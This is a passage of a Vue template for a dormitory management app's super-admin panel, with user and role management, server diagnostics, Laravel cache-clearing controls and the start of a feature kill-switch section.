<template>
    <div>
        <AppPageHeader
            :title="t('system.title')"
            :subtitle="t('system.subtitle')"
            :eyebrow="t('system.eyebrow')"
            :refresh="true"
            :busy="loading"
            @refresh="loadAll"
        >
            <template #actions>
                <button
                    type="button"
                    class="btn btn-secondary btn-sm"
                    :disabled="backupBusy"
                    title="Download every table and every row as one .sql file"
                    @click="downloadDatabaseBackup"
                >
                    <Download class="h-4 w-4" :class="{ 'animate-pulse': backupBusy }" />
                    {{ backupBusy ? t('system.actions.saving') : t('system.actions.save') }}
                </button>
                <button
                    type="button"
                    class="btn btn-secondary btn-sm"
                    :disabled="cacheBusy"
                    @click="runClearCache('all')"
                >
                    <RefreshCw class="h-4 w-4" :class="{ 'animate-spin': cacheBusy }" />
                    {{ t('system.actions.cache') }}
                </button>
                <button
                    type="button"
                    class="btn btn-secondary btn-sm border-rose-300/80 bg-rose-50/60 text-rose-700 hover:bg-rose-100 hover:text-rose-800 dark:border-rose-500/30 dark:bg-rose-950/30 dark:text-rose-300 dark:hover:bg-rose-900/40"
                    @click="showQuickRoleModal = true"
                >
                    <Zap class="h-4 w-4 text-rose-600 dark:text-rose-400" />
                    <span>{{ t('system.actions.billing') }}</span>
                </button>
                <button
                    type="button"
                    class="btn btn-primary btn-sm bg-gradient-to-r from-rose-600 to-brand-600 hover:from-rose-500 hover:to-brand-500 border-none text-white shadow-md shadow-rose-500/20"
                    @click="openCreateModal"
                >
                    <UserPlus class="h-4 w-4" />
                    {{ t('system.actions.account') }}
                </button>
            </template>
        </AppPageHeader>

        <!-- Developer Mode Pill Banner -->
        <div class="mb-6 flex flex-wrap items-center justify-between gap-3 rounded-2xl border border-rose-500/25 bg-rose-500/5 p-4 backdrop-blur-sm dark:border-rose-500/30 dark:bg-rose-950/20">
            <div class="flex items-center gap-3">
                <span class="flex h-9 w-9 shrink-0 items-center justify-center rounded-xl bg-gradient-to-br from-rose-600 to-amber-500 text-white shadow-sm">
                    <ShieldAlert class="h-5 w-5" />
                </span>
                <div>
                    <div class="flex flex-wrap items-center gap-2">
                        <span class="text-sm font-bold text-slate-900 dark:text-white">{{ t('system.banner.title') }}</span>
                        <span class="badge badge-rose text-[10px] font-bold tracking-wider uppercase">super_admin</span>
                    </div>
                    <p class="text-xs text-slate-500 dark:text-slate-400">
                        {{ t('system.banner.body') }}
                    </p>
                </div>
            </div>

            <!-- Tab Buttons: six pills carrying English and Khmer labels are
                 wider than a 320px card, and this row used to be a plain flex
                 row - so the last tabs sat outside the card and the page itself
                 scrolled sideways under the thumb instead of the strip. On a
                 phone the strip now takes a row of its own and scrolls inside
                 itself; from sm up it is the same inline group as before, and
                 it may use two lines rather than run off the edge. -->
            <div
                ref="tabStrip"
                class="scrollbar-hide flex w-full items-center gap-1 overflow-x-auto rounded-xl bg-slate-100 p-1 sm:w-auto sm:flex-wrap sm:overflow-visible dark:bg-white/5"
            >
                <button
                    type="button"
                    data-tab="users"
                    class="flex shrink-0 items-center gap-2 rounded-lg px-3 py-1.5 text-xs font-semibold whitespace-nowrap transition"
                    :class="activeTab === 'users' ? 'bg-white text-slate-900 shadow-sm dark:bg-surface-dark dark:text-white' : 'text-slate-500 hover:text-slate-900 dark:text-slate-400 dark:hover:text-white'"
                    @click="openTab('users')"
                >
                    <Users class="h-4 w-4" />
                    {{ t('system.tabs.users') }}
                    <span v-if="counts.total" class="rounded-full bg-slate-200/80 px-1.5 py-0.2 text-[10px] dark:bg-white/10">
                        {{ counts.total }}
                    </span>
                </button>
                <button
                    type="button"
                    data-tab="system"
                    class="flex shrink-0 items-center gap-2 rounded-lg px-3 py-1.5 text-xs font-semibold whitespace-nowrap transition"
                    :class="activeTab === 'system' ? 'bg-white text-slate-900 shadow-sm dark:bg-surface-dark dark:text-white' : 'text-slate-500 hover:text-slate-900 dark:text-slate-400 dark:hover:text-white'"
                    @click="openTab('system')"
                >
                    <Cpu class="h-4 w-4" />
                    {{ t('system.tabs.system') }}
                </button>
                <button
                    type="button"
                    data-tab="cache"
                    class="flex shrink-0 items-center gap-2 rounded-lg px-3 py-1.5 text-xs font-semibold whitespace-nowrap transition"
                    :class="activeTab === 'cache' ? 'bg-white text-slate-900 shadow-sm dark:bg-surface-dark dark:text-white' : 'text-slate-500 hover:text-slate-900 dark:text-slate-400 dark:hover:text-white'"
                    @click="openTab('cache')"
                >
                    <Terminal class="h-4 w-4" />
                    {{ t('system.tabs.cache') }}
                </button>
                <button
                    type="button"
                    data-tab="features"
                    class="flex shrink-0 items-center gap-2 rounded-lg px-3 py-1.5 text-xs font-semibold whitespace-nowrap transition"
                    :class="activeTab === 'features' ? 'bg-white text-slate-900 shadow-sm dark:bg-surface-dark dark:text-white' : 'text-slate-500 hover:text-slate-900 dark:text-slate-400 dark:hover:text-white'"
                    @click="openTab('features')"
                >
                    <ToggleRight class="h-4 w-4" />
                    {{ t('system.tabs.features') }}
                    <span v-if="featureCounts.disabled > 0" class="rounded-full bg-rose-500/20 text-rose-600 px-1.5 py-0.2 text-[10px] font-bold dark:text-rose-400">
                        {{ t('system.tabs.off', { count: featureCounts.disabled }) }}
                    </span>
                </button>
                <button
                    type="button"
                    data-tab="audit"
                    class="flex shrink-0 items-center gap-2 rounded-lg px-3 py-1.5 text-xs font-semibold whitespace-nowrap transition"
                    :class="activeTab === 'audit' ? 'bg-white text-slate-900 shadow-sm dark:bg-surface-dark dark:text-white' : 'text-slate-500 hover:text-slate-900 dark:text-slate-400 dark:hover:text-white'"
                    @click="openTab('audit')"
                >
                    <ShieldAlert class="h-4 w-4 text-rose-500" />
                    {{ t('system.tabs.audit') }}
                    <span v-if="auditStats.total_attacks > 0" class="rounded-full bg-rose-600 text-white px-1.5 py-0.2 text-[10px] font-bold animate-pulse">
                        {{ t('system.tabs.threats', { count: auditStats.total_attacks }) }}
                    </span>
                </button>
                <button
                    type="button"
                    data-tab="defense"
                    class="flex shrink-0 items-center gap-2 rounded-lg px-3 py-1.5 text-xs font-semibold whitespace-nowrap transition"
                    :class="activeTab === 'defense' ? 'bg-white text-slate-900 shadow-sm dark:bg-surface-dark dark:text-white' : 'text-slate-500 hover:text-slate-900 dark:text-slate-400 dark:hover:text-white'"
                    @click="openTab('defense')"
                >
                    <ShieldCheck class="h-4 w-4 text-emerald-500" />
                    {{ t('system.tabs.defense') }}
                    <span v-if="defenseStats.total_active_bans > 0" class="rounded-full bg-rose-600 text-white px-1.5 py-0.2 text-[10px] font-bold animate-pulse">
                        {{ t('system.tabs.jailed', { count: defenseStats.total_active_bans }) }}
                    </span>
                </button>
            </div>
        </div>
        <!-- ─────────────────────────────────────────────────────────────────
             TAB 1: USERS & ROLES
        ─────────────────────────────────────────────────────────────────── -->
        <div v-if="activeTab === 'users'">
            <!-- Role & Status Stat Cards -->
            <div class="mb-5 grid gap-4 sm:grid-cols-2 lg:grid-cols-3 xl:grid-cols-6">
                <div
                    class="card card-hover card-interactive card-sheen p-4.5 transition-all duration-300"
                    :class="{ 'ring-2 ring-brand-500 shadow-glow': roleFilter === '' && !suspendedFilter }"
                    @click="setRoleFilter(''); suspendedFilter = ''; fetchUsers()"
                >
                    <div class="flex items-center justify-between">
                        <span class="text-xs font-bold uppercase tracking-wider text-slate-500 dark:text-slate-400">Total Users</span>
                        <span class="icon-chip bg-slate-100 text-slate-600 dark:bg-white/10 dark:text-slate-300">
                            <Users class="h-4 w-4" />
                        </span>
                    </div>
                    <p class="mt-2.5 text-2xl font-black tracking-tight text-slate-900 tabular-nums dark:text-white">{{ counts.total || 0 }}</p>
                    <p class="mt-1 text-[11px] font-medium text-slate-400">All registered accounts</p>
                </div>

                <div
                    class="card card-hover card-interactive card-sheen p-4.5 transition-all duration-300"
                    :class="{ 'ring-2 ring-rose-500 shadow-md shadow-rose-500/20 card-accent-rose': roleFilter === 'super_admin' && !suspendedFilter }"
                    @click="setRoleFilter('super_admin'); suspendedFilter = ''; fetchUsers()"
                >
                    <div class="flex items-center justify-between">
                        <span class="text-xs font-bold uppercase tracking-wider text-rose-600 dark:text-rose-400">Super Admins</span>
                        <span class="icon-chip bg-rose-50 text-rose-600 dark:bg-rose-500/10 dark:text-rose-400">
                            <ShieldAlert class="h-4 w-4" />
                        </span>
                    </div>
                    <p class="mt-2.5 text-2xl font-black tracking-tight text-rose-600 tabular-nums dark:text-rose-400">{{ counts.super_admin || 0 }}</p>
                    <p class="mt-1 text-[11px] font-medium text-slate-400">Developer root accounts</p>
                </div>

                <div
                    class="card card-hover card-interactive card-sheen p-4.5 transition-all duration-300"
                    :class="{ 'ring-2 ring-violet-500 shadow-md shadow-violet-500/20 card-accent-brand': roleFilter === 'admin' && !suspendedFilter }"
                    @click="setRoleFilter('admin'); suspendedFilter = ''; fetchUsers()"
                >
                    <div class="flex items-center justify-between">
                        <span class="text-xs font-bold uppercase tracking-wider text-violet-600 dark:text-violet-400">Administrators</span>
                        <span class="icon-chip bg-violet-50 text-violet-600 dark:bg-violet-500/10 dark:text-violet-400">
                            <Building2 class="h-4 w-4" />
                        </span>
                    </div>
                    <p class="mt-2.5 text-2xl font-black tracking-tight text-violet-600 tabular-nums dark:text-violet-400">{{ counts.admin || 0 }}</p>
                    <p class="mt-1 text-[11px] font-medium text-slate-400">Dorm office managers</p>
                </div>

                <div
                    class="card card-hover card-interactive card-sheen p-4.5 transition-all duration-300"
                    :class="{ 'ring-2 ring-sky-500 shadow-md shadow-sky-500/20': roleFilter === 'leader' && !suspendedFilter }"
                    @click="setRoleFilter('leader'); suspendedFilter = ''; fetchUsers()"
                >
                    <div class="flex items-center justify-between">
                        <span class="text-xs font-bold uppercase tracking-wider text-sky-600 dark:text-sky-400">Floor Leaders</span>
                        <span class="icon-chip bg-sky-50 text-sky-600 dark:bg-sky-500/10 dark:text-sky-400">
                            <ShieldCheck class="h-4 w-4" />
                        </span>
                    </div>
                    <p class="mt-2.5 text-2xl font-black tracking-tight text-sky-600 tabular-nums dark:text-sky-400">{{ counts.leader || 0 }}</p>
                    <p class="mt-1 text-[11px] font-medium text-slate-400">Floor supervisors</p>
                </div>

                <div
                    class="card card-hover card-interactive card-sheen p-4.5 transition-all duration-300"
                    :class="{ 'ring-2 ring-slate-500 shadow-md shadow-slate-500/20': roleFilter === 'student' && !suspendedFilter }"
                    @click="setRoleFilter('student'); suspendedFilter = ''; fetchUsers()"
                >
                    <div class="flex items-center justify-between">
                        <span class="text-xs font-bold uppercase tracking-wider text-slate-600 dark:text-slate-300">Students</span>
                        <span class="icon-chip bg-slate-100 text-slate-600 dark:bg-white/10 dark:text-slate-300">
                            <GraduationCap class="h-4 w-4" />
                        </span>
                    </div>
                    <p class="mt-2.5 text-2xl font-black tracking-tight text-slate-800 tabular-nums dark:text-slate-200">{{ counts.student || 0 }}</p>
                    <p class="mt-1 text-[11px] font-medium text-slate-400">Dormitory residents</p>
                </div>

                <div
                    class="card card-hover card-interactive card-sheen p-4.5 transition-all duration-300"
                    :class="{ 'ring-2 ring-rose-500 card-accent-rose shadow-md shadow-rose-500/20': suspendedFilter === 'true' }"
                    @click="toggleSuspendedFilter"
                >
                    <div class="flex items-center justify-between">
                        <span class="text-xs font-bold uppercase tracking-wider text-rose-600 dark:text-rose-400">Suspended</span>
                        <span class="icon-chip bg-rose-100 text-rose-600 dark:bg-rose-500/20 dark:text-rose-400">
                            <Ban class="h-4 w-4" />
                        </span>
                    </div>
                    <p class="mt-2.5 text-2xl font-black tracking-tight text-rose-600 tabular-nums dark:text-rose-400">{{ counts.suspended || 0 }}</p>
                    <p class="mt-1 text-[11px] font-medium text-slate-400">Temporarily blocked</p>
                </div>
            </div>

            <!-- Filters Bar -->
            <div class="card mb-5 p-4">
                <div class="flex flex-wrap items-center justify-between gap-3">
                    <div class="flex w-full min-w-0 flex-1 items-center gap-2 sm:min-w-[260px]">
                        <div class="relative w-full max-w-md">
                            <Search class="pointer-events-none absolute left-3 top-1/2 h-4 w-4 -translate-y-1/2 text-slate-400" />
                            <input
                                v-model="search"
                                type="text"
                                placeholder="Search by name, email, or phone…"
                                class="input pl-9"
                                @input="debouncedFetchUsers"
                            />
                        </div>
                        <button
                            v-if="search"
                            type="button"
                            class="btn btn-ghost btn-sm"
                            @click="search = ''; fetchUsers()"
                        >
                            Clear
                        </button>
                    </div>

                    <!-- Role Pills -->
                    <div class="flex flex-wrap items-center gap-1.5">
                        <button
                            v-for="r in roleOptions"
                            :key="r.value"
                            type="button"
                            class="rounded-lg px-2.5 py-1 text-xs font-medium transition"
                            :class="roleFilter === r.value ? 'bg-brand-600 text-white shadow-sm dark:bg-brand-500' : 'bg-slate-100 text-slate-600 hover:bg-slate-200 dark:bg-white/5 dark:text-slate-300 dark:hover:bg-white/10'"
                            @click="setRoleFilter(r.value)"
                        >
                            {{ r.label }}
                        </button>
                    </div>
                </div>
            </div>

            <!-- Users Table -->
            <div class="card card-sheen overflow-hidden shadow-card">
                <div v-if="loadingUsers" class="p-8 text-center">
                    <RefreshCw class="mx-auto h-7 w-7 animate-spin text-brand-500" />
                    <p class="mt-2 text-xs text-slate-400">Loading system users…</p>
                </div>

                <div v-else-if="users.length === 0" class="p-8 text-center">
                    <AppEmpty
                        title="No users found"
                        message="Try clearing your search query or role filter."
                        :icon="Users"
                    />
                </div>

                <div v-else class="scrollbar-thin overflow-x-auto">
                    <table class="table">
                        <thead>
                            <tr>
                                <th>User</th>
                                <th>Role</th>
                                <th>Status</th>
                                <th>Contact</th>
                                <th>Residence</th>
                                <th>Created</th>
                                <th class="text-right">Actions</th>
                            </tr>
                        </thead>
                        <tbody>
                            <tr
                                v-for="user in users"
                                :key="user.id"
                                class="transition hover:bg-slate-50/50 dark:hover:bg-white/[0.02]"
                                :class="{ 'bg-rose-50/30 dark:bg-rose-950/10': user.is_suspended }"
                            >
                                <td class="px-5 py-3.5">
                                    <div class="flex items-center gap-3">
                                        <AppAvatar :name="user.name" size="sm" />
                                        <div class="min-w-0">
                                            <div class="flex items-center gap-1.5">
                                                <p class="truncate font-semibold text-slate-900 dark:text-white">
                                                    {{ user.name }}
                                                </p>
                                                <span
                                                    v-if="user.id === auth.user?.id"
                                                    class="rounded bg-brand-100 px-1 py-0.2 text-[9px] font-bold text-brand-700 dark:bg-brand-950 dark:text-brand-300"
                                                >
                                                    You
                                                </span>
                                                <span
                                                    v-if="user.is_suspended"
                                                    class="rounded bg-rose-100 px-1.5 py-0.2 text-[9px] font-bold text-rose-700 dark:bg-rose-950 dark:text-rose-300 uppercase"
                                                >
                                                    Suspended
                                                </span>
                                            </div>
                                            <p class="truncate text-xs text-slate-400">{{ user.email }}</p>
                                            <p
                                                v-if="user.is_suspended"
                                                class="mt-0.5 truncate text-[11px] font-medium text-rose-600 dark:text-rose-400 flex items-center gap-1"
                                                :title="`Reopens: ${formatDateTime(user.suspended_until)} · Reason: ${user.suspended_reason}`"
                                            >
                                                <Clock class="h-3 w-3 shrink-0" />
                                                <span>Reopens {{ formatDateTime(user.suspended_until) }}</span>
                                            </p>
                                        </div>
                                    </div>
                                </td>

                                <td class="px-4 py-3.5">
                                    <span
                                        class="inline-flex items-center gap-1 rounded-full px-2.5 py-0.5 text-xs font-bold"
                                        :class="roleBadgeClasses(user.role)"
                                    >
                                        <ShieldAlert v-if="user.role === 'super_admin'" class="h-3 w-3" />
                                        <Building2 v-else-if="user.role === 'admin'" class="h-3 w-3" />
                                        <ShieldCheck v-else-if="user.role === 'leader'" class="h-3 w-3" />
                                        <GraduationCap v-else class="h-3 w-3" />
                                        {{ formatRole(user.role) }}
                                    </span>
                                </td>

                                <td class="px-4 py-3.5">
                                    <span
                                        v-if="user.is_suspended"
                                        class="inline-flex items-center gap-1 rounded-full border border-rose-200 bg-rose-50 px-2 py-0.5 text-xs font-bold text-rose-700 dark:border-rose-900/40 dark:bg-rose-950/40 dark:text-rose-300"
                                        :title="`Reopens: ${formatDateTime(user.suspended_until)}\nReason: ${user.suspended_reason || 'N/A'}`"
                                    >
                                        <Ban class="h-3 w-3" />
                                        Suspended
                                    </span>
                                    <span
                                        v-else
                                        class="inline-flex items-center gap-1 rounded-full border border-emerald-200 bg-emerald-50 px-2 py-0.5 text-xs font-bold text-emerald-700 dark:border-emerald-900/40 dark:bg-emerald-950/40 dark:text-emerald-300"
                                    >
                                        <CheckCircle2 class="h-3 w-3" />
                                        Active
                                    </span>
                                </td>

                                <td class="px-4 py-3.5 text-xs">
                                    <span v-if="user.phone" class="font-mono">{{ user.phone }}</span>
                                    <span v-else class="text-slate-400 italic">No phone</span>
                                </td>

                                <td class="px-4 py-3.5 text-xs">
                                    <div v-if="user.student?.bed">
                                        <p class="font-medium text-slate-800 dark:text-slate-200">
                                            Room {{ user.student.bed.room?.room_number || '?' }} · Bed {{ user.student.bed.bed_number }}
                                        </p>
                                        <p class="text-[11px] text-slate-400">
                                            {{ user.student.bed.room?.floor?.building?.dorm?.name || 'Dorm' }}
                                        </p>
                                    </div>
                                    <span v-else class="text-slate-400">—</span>
                                </td>

                                <td class="px-4 py-3.5 text-xs text-slate-400">
                                    {{ formatDate(user.created_at) }}
                                </td>

                                <td class="px-5 py-3.5 text-right">
                                    <div class="flex items-center justify-end gap-1">
                                        <!-- Suspend / Unsuspend Action Button -->
                                        <button
                                            v-if="user.is_suspended"
                                            type="button"
                                            class="btn btn-ghost btn-xs text-emerald-600 hover:text-emerald-700 dark:text-emerald-400 font-semibold"
                                            title="Unsuspend / Reopen Account"
                                            @click="handleUnsuspend(user)"
                                        >
                                            <CheckCircle2 class="h-3.5 w-3.5" />
                                            Reopen
                                        </button>
                                        <button
                                            v-else
                                            type="button"
                                            class="btn btn-ghost btn-xs text-rose-600 hover:text-rose-700 dark:text-rose-400"
                                            :disabled="user.id === auth.user?.id || user.role === 'super_admin'"
                                            title="Temporarily Suspend Account"
                                            @click="openSuspendModal(user)"
                                        >
                                            <Ban class="h-3.5 w-3.5" />
                                            Suspend
                                        </button>

                                        <button
                                            type="button"
                                            class="btn btn-ghost btn-xs text-brand-600 hover:text-brand-700 dark:text-brand-400"
                                            title="Change Role"
                                            @click="openRoleModal(user)"
                                        >
                                            <ShieldAlert class="h-3.5 w-3.5" />
                                            Role
                                        </button>
                                        <button
                                            type="button"
                                            class="btn btn-ghost btn-xs text-amber-600 hover:text-amber-700 dark:text-amber-400"
                                            title="Reset Password"
                                            @click="openPasswordModal(user)"
                                        >
                                            <KeyRound class="h-3.5 w-3.5" />
                                            Password
                                        </button>
                                        <button
                                            type="button"
                                            class="btn btn-ghost btn-xs text-slate-600 hover:text-slate-900 dark:text-slate-300"
                                            title="Edit User Details"
                                            @click="openEditModal(user)"
                                        >
                                            <Pencil class="h-3.5 w-3.5" />
                                        </button>
                                        <button
                                            type="button"
                                            class="btn btn-ghost btn-xs text-rose-600 hover:text-rose-700 dark:text-rose-400"
                                            :disabled="user.id === auth.user?.id"
                                            title="Delete User"
                                            @click="deleteUser(user)"
                                        >
                                            <Trash2 class="h-3.5 w-3.5" />
                                        </button>
                                    </div>
                                </td>
                            </tr>
                        </tbody>
                    </table>
                </div>

                <!-- Pagination footer -->
                <div v-if="pagination.total > pagination.per_page" class="border-t border-slate-100 p-4 dark:border-white/5">
                    <div class="flex flex-wrap items-center justify-between gap-3 text-xs text-slate-500">
                        <p>
                            Showing {{ (pagination.current_page - 1) * pagination.per_page + 1 }} to
                            {{ Math.min(pagination.current_page * pagination.per_page, pagination.total) }} of
                            {{ pagination.total }} users
                        </p>
                        <div class="flex items-center gap-1">
                            <button
                                type="button"
                                class="btn btn-secondary btn-xs"
                                :disabled="pagination.current_page <= 1"
                                @click="changePage(pagination.current_page - 1)"
                            >
                                Previous
                            </button>
                            <span class="px-2 text-xs font-semibold text-slate-700 dark:text-slate-300">
                                {{ pagination.current_page }} / {{ pagination.last_page }}
                            </span>
                            <button
                                type="button"
                                class="btn btn-secondary btn-xs"
                                :disabled="pagination.current_page >= pagination.last_page"
                                @click="changePage(pagination.current_page + 1)"
                            >
                                Next
                            </button>
                        </div>
                    </div>
                </div>
            </div>
        </div>

        <!-- ───────────────────────────────────────────────────────────────────
             TAB 2: SYSTEM DIAGNOSTICS & ENTITIES BREAKDOWN
        ─────────────────────────────────────────────────────────────────── -->
        <div v-else-if="activeTab === 'system'">
            <!-- Environment Cards -->
            <div class="mb-6 grid gap-4 sm:grid-cols-2 lg:grid-cols-4">
                <div class="card p-4">
                    <p class="text-xs font-semibold text-slate-400 uppercase tracking-wider">Runtime & Framework</p>
                    <div class="mt-3 flex items-center justify-between">
                        <div>
                            <p class="text-lg font-black text-slate-900 dark:text-white">PHP {{ systemInfo.php_version }}</p>
                            <p class="text-xs text-brand-600 dark:text-brand-400 font-semibold">Laravel {{ systemInfo.laravel_version }}</p>
                        </div>
                        <span class="icon-chip bg-brand-50 text-brand-600 dark:bg-brand-500/10 dark:text-brand-400">
                            <Cpu class="h-5 w-5" />
                        </span>
                    </div>
                </div>

                <div class="card p-4">
                    <p class="text-xs font-semibold text-slate-400 uppercase tracking-wider">Database Engine</p>
                    <div class="mt-3 flex items-center justify-between">
                        <div>
                            <p class="text-lg font-black uppercase text-slate-900 dark:text-white">{{ systemInfo.database_driver }}</p>
                            <p class="truncate text-xs text-slate-500 max-w-[170px]" :title="systemInfo.database_host">
                                {{ systemInfo.database_host || 'localhost' }}
                            </p>
                        </div>
                        <span class="icon-chip bg-emerald-50 text-emerald-600 dark:bg-emerald-500/10 dark:text-emerald-400">
                            <Database class="h-5 w-5" />
                        </span>
                    </div>
                </div>

                <div class="card p-4">
                    <p class="text-xs font-semibold text-slate-400 uppercase tracking-wider">Environment & Debug</p>
                    <div class="mt-3 flex items-center justify-between">
                        <div>
                            <p class="text-lg font-black capitalize text-slate-900 dark:text-white">{{ systemInfo.environment }}</p>
                            <p class="text-xs font-semibold" :class="systemInfo.debug_mode ? 'text-amber-600' : 'text-emerald-600'">
                                {{ systemInfo.debug_mode ? 'Debug Active (true)' : 'Debug Disabled (false)' }}
                            </p>
                        </div>
                        <span class="icon-chip bg-amber-50 text-amber-600 dark:bg-amber-500/10 dark:text-amber-400">
                            <Sliders class="h-5 w-5" />
                        </span>
                    </div>
                </div>

                <div class="card p-4">
                    <p class="text-xs font-semibold text-slate-400 uppercase tracking-wider">Server Time & Zone</p>
                    <div class="mt-3 flex items-center justify-between">
                        <div>
                            <p class="text-lg font-black text-slate-900 dark:text-white">{{ formatClock(systemInfo.server_time) }}</p>
                            <p class="text-xs text-slate-500">{{ systemInfo.timezone }}</p>
                        </div>
                        <span class="icon-chip bg-sky-50 text-sky-600 dark:bg-sky-500/10 dark:text-sky-400">
                            <Clock class="h-5 w-5" />
                        </span>
                    </div>
                </div>
            </div>

            <!-- Database Entity Grid -->
            <div class="card p-6">
                <div class="mb-5 flex items-center justify-between">
                    <div>
                        <h2 class="text-base font-bold text-slate-900 dark:text-white">Database Entities Breakdown</h2>
                        <p class="text-xs text-slate-500 dark:text-slate-400">Live row counts across all dormitory models</p>
                    </div>
                    <div class="flex flex-wrap items-center gap-2">
                        <button type="button" class="btn btn-secondary btn-xs" @click="fetchSystemInfo">
                            <RefreshCw class="h-3.5 w-3.5" :class="{ 'animate-spin': loadingSystem }" />
                            Sync Counts
                        </button>
                        <button
                            type="button"
                            class="btn btn-primary btn-xs bg-gradient-to-r from-emerald-600 to-brand-600 hover:from-emerald-500 hover:to-brand-500 border-none text-white shadow-sm"
                            :disabled="backupBusy"
                            title="Download every table and every row as one .sql file"
                            @click="downloadDatabaseBackup"
                        >
                            <Download class="h-3.5 w-3.5" :class="{ 'animate-pulse': backupBusy }" />
                            {{ backupBusy ? 'Preparing…' : 'Save All Data' }}
                        </button>
                    </div>
                </div>

                <div class="grid gap-3 sm:grid-cols-2 md:grid-cols-3 lg:grid-cols-4 xl:grid-cols-7">
                    <div
                        v-for="(count, key) in entityStats"
                        :key="key"
                        class="rounded-xl border border-slate-100 bg-slate-50/50 p-3.5 transition hover:bg-slate-100/50 dark:border-white/5 dark:bg-white/[0.02] dark:hover:bg-white/[0.05]"
                    >
                        <p class="text-[11px] font-semibold text-slate-400 uppercase tracking-wider">
                            {{ humaniseEntity(key) }}
                        </p>
                        <p class="mt-1 text-2xl font-black text-slate-900 dark:text-white">
                            {{ count }}
                        </p>
                    </div>
                </div>
            </div>
        </div>

        <!-- ───────────────────────────────────────────────────────────────────
             TAB 3: CACHE TERMINAL
        ─────────────────────────────────────────────────────────────────── -->
        <div v-else-if="activeTab === 'cache'">
            <div class="grid gap-6 lg:grid-cols-3">
                <!-- Action Buttons -->
                <div class="space-y-3">
                    <div class="card p-5">
                        <h3 class="text-sm font-bold text-slate-900 dark:text-white">Cache Clearing Controls</h3>
                        <p class="mt-1 text-xs text-slate-500 dark:text-slate-400 leading-relaxed">
                            Clear cached configurations, compiled routes, blade views, and application key-value cache.
                        </p>

                        <div class="mt-4 space-y-2">
                            <button
                                type="button"
                                class="btn btn-secondary w-full justify-between text-xs"
                                :disabled="cacheBusy"
                                @click="runClearCache('cache')"
                            >
                                <span class="flex items-center gap-2">
                                    <Database class="h-4 w-4 text-emerald-500" />
                                    Application Cache
                                </span>
                                <code class="text-[10px] text-slate-400">cache:clear</code>
                            </button>

                            <button
                                type="button"
                                class="btn btn-secondary w-full justify-between text-xs"
                                :disabled="cacheBusy"
                                @click="runClearCache('config')"
                            >
                                <span class="flex items-center gap-2">
                                    <Sliders class="h-4 w-4 text-amber-500" />
                                    Configuration Cache
                                </span>
                                <code class="text-[10px] text-slate-400">config:clear</code>
                            </button>

                            <button
                                type="button"
                                class="btn btn-secondary w-full justify-between text-xs"
                                :disabled="cacheBusy"
                                @click="runClearCache('route')"
                            >
                                <span class="flex items-center gap-2">
                                    <Compass class="h-4 w-4 text-sky-500" />
                                    Route Cache
                                </span>
                                <code class="text-[10px] text-slate-400">route:clear</code>
                            </button>

                            <button
                                type="button"
                                class="btn btn-secondary w-full justify-between text-xs"
                                :disabled="cacheBusy"
                                @click="runClearCache('view')"
                            >
                                <span class="flex items-center gap-2">
                                    <Eye class="h-4 w-4 text-violet-500" />
                                    View / Blade Cache
                                </span>
                                <code class="text-[10px] text-slate-400">view:clear</code>
                            </button>

                            <div class="pt-2">
                                <button
                                    type="button"
                                    class="btn btn-primary w-full justify-center bg-gradient-to-r from-rose-600 to-brand-600 hover:from-rose-500 hover:to-brand-500 border-none text-white shadow-md text-xs"
                                    :disabled="cacheBusy"
                                    @click="runClearCache('all')"
                                >
                                    <RefreshCw class="h-4 w-4" :class="{ 'animate-spin': cacheBusy }" />
                                    Purge All System Caches
                                </button>
                            </div>
                        </div>
                    </div>
                </div>

                <!-- Terminal Output Window -->
                <div class="lg:col-span-2">
                    <div class="card overflow-hidden bg-slate-950 font-mono text-xs text-slate-200 border-slate-800 shadow-xl">
                        <div class="flex items-center justify-between border-b border-slate-800 bg-slate-900/80 px-4 py-2.5">
                            <div class="flex items-center gap-2">
                                <span class="h-3 w-3 rounded-full bg-rose-500/80 inline-block" />
                                <span class="h-3 w-3 rounded-full bg-amber-500/80 inline-block" />
                                <span class="h-3 w-3 rounded-full bg-emerald-500/80 inline-block" />
                                <span class="ml-2 text-[11px] font-semibold text-slate-400">artisan@gscdorm-backend:~</span>
                            </div>
                            <span v-if="cacheBusy" class="flex items-center gap-1.5 text-[10px] text-amber-400">
                                <RefreshCw class="h-3 w-3 animate-spin" />
                                executing…
                            </span>
                            <span v-else class="text-[10px] text-emerald-400">ready</span>
                        </div>

                        <div class="p-4 space-y-3 min-h-[320px] max-h-[500px] overflow-y-auto">
                            <div v-for="(log, idx) in terminalLogs" :key="idx" class="space-y-1">
                                <p class="text-brand-400">
                                    <span class="text-slate-500">$</span> {{ log.command }}
                                </p>
                                <pre class="text-slate-300 text-[11px] whitespace-pre-wrap leading-relaxed">{{ log.output }}</pre>
                            </div>

                            <p class="text-slate-600 animate-pulse">$ ▋</p>
                        </div>
                    </div>
                </div>
            </div>
        </div>

        <!-- ───────────────────────────────────────────────────────────────────
             TAB 4: FUNCTION & ROUTE KILL-SWITCH
        ─────────────────────────────────────────────────────────────────── -->
        <div v-if="activeTab === 'features'" class="space-y-6">
            <!-- Stat Overview Cards -->
            <div class="grid gap-4 sm:grid-cols-2 lg:grid-cols-4">
                <div class="card p-4">
                    <div class="flex items-center justify-between">
                        <span class="text-xs font-semibold text-slate-500 dark:text-slate-400">Predefined Functions</span>
                        <span class="icon-chip bg-slate-100 text-slate-600 dark:bg-white/10 dark:text-slate-300">
                            <Layers class="h-4 w-4" />
                        </span>
                    </div>
                    <p class="mt-2 text-2xl font-black text-slate-900 dark:text-white">{{ featureCounts.total || 10 }}</p>
                    <p class="mt-0.5 text-[11px] text-slate-400">Core system modules</p>
                </div>

                <div class="card p-4">
                    <div class="flex items-center justify-between">
                        <span class="text-xs font-semibold text-emerald-600 dark:text-emerald-400">Active (Online)</span>
                        <span class="icon-chip bg-emerald-50 text-emerald-600 dark:bg-emerald-500/10 dark:text-emerald-400">
                            <CheckCircle2 class="h-4 w-4" />
                        </span>
                    </div>
                    <p class="mt-2 text-2xl font-black text-emerald-600 dark:text-emerald-400">{{ featureCounts.enabled }}</p>
                    <p class="mt-0.5 text-[11px] text-slate-400">Public user access allowed</p>
                </div>

                <div class="card p-4">
                    <div class="flex items-center justify-between">
                        <span class="text-xs font-semibold text-rose-600 dark:text-rose-400">Disabled (Killed)</span>
                        <span class="icon-chip bg-rose-50 text-rose-600 dark:bg-rose-500/10 dark:text-rose-400">
                            <Ban class="h-4 w-4" />
                        </span>
                    </div>
                    <p class="mt-2 text-2xl font-black text-rose-600 dark:text-rose-400">{{ featureCounts.disabled }}</p>
                    <p class="mt-0.5 text-[11px] text-slate-400">Blocked with HTTP 503</p>
                </div>

